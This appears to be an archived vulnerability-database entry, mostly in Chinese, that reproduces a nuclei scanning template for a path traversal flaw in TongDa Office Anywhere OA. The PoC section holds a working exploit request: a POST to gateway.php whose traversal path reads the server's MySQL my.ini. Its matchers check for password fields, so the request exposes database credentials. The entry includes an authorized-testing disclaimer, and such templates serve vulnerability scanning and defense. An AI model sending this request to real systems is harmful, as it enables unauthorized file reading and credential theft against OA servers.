---
title: 'tongda-path-traversal: Office Anywhere TongDa - Path Traversal'
cve: ''
severity: 高危
type: ''
vendor: 通达
product: Office Anywhere TongDa
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-path-traversal.yaml
biupoc_url: https://poc.biu.life/ti/WAm7yyGiHCanfK6isXcQasQdZ8kDEdpqMbiR0WhtICzD6plpPv60r6pTO0Cs341UGZhb5H36s0fyjqq7-v8qxjqTL7BBoAMvhD5YiPwO
references:
- https://beaglesecurity.com/blog/vulnerability/oa-tongda-path-traversal.html
- https://s4e.io/tools/office-anywhere-tongda-path-traversal
- https://www.fortiguard.com/encyclopedia/ips/48873
- https://github.com/mastersir-lab/nuclei-yaml-poc/blob/main/oa-tongda-path-traversal.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/oa-tongda-path-traversal.yaml
---

# tongda-path-traversal: Office Anywhere TongDa - Path Traversal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WAm7yyGiHCanfK6isXcQasQdZ8kDEdpqMbiR0WhtICzD6plpPv60r6pTO0Cs341UGZhb5H36s0fyjqq7-v8qxjqTL7BBoAMvhD5YiPwO) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Office Anywhere TongDa
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Office Anywhere (OA) is susceptible to path traversal vulnerabilities which can be leveraged to perform remote code execution.

## PoC

```yaml
id: tongda-path-traversal

info:
  name: Office Anywhere TongDa - Path Traversal
  author: pikpikcu
  severity: critical
  description: |
    Office Anywhere (OA) is susceptible to path traversal vulnerabilities which can be leveraged to perform remote code execution.
  reference:
    - https://github.com/jas502n/OA-tongda-RCE
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-23
  metadata:
    max-request: 1
  tags: tongda,lfi,vuln

http:
  - raw:
      - |
        POST /ispirit/interface/gateway.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        json={"url":"/general/../../mysql5/my.ini"}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "[mysql]"
          - "password="
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100e7f1b2d414fc001d80d09403cfd712021732e10bb2686db6bcc8a5498110c85c0220318a978c5bdeca559078de84676abc1af32ebfe314d38069b4c876f9ae17a659:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tongda-path-traversal-office-anywhere-tongda-path-traversal.yaml`](../../pocs/2025/2025_tongda-path-traversal-office-anywhere-tongda-path-traversal.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-path-traversal.yaml
- https://beaglesecurity.com/blog/vulnerability/oa-tongda-path-traversal.html
- https://s4e.io/tools/office-anywhere-tongda-path-traversal
- https://www.fortiguard.com/encyclopedia/ips/48873
- https://github.com/mastersir-lab/nuclei-yaml-poc/blob/main/oa-tongda-path-traversal.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/oa-tongda-path-traversal.yaml
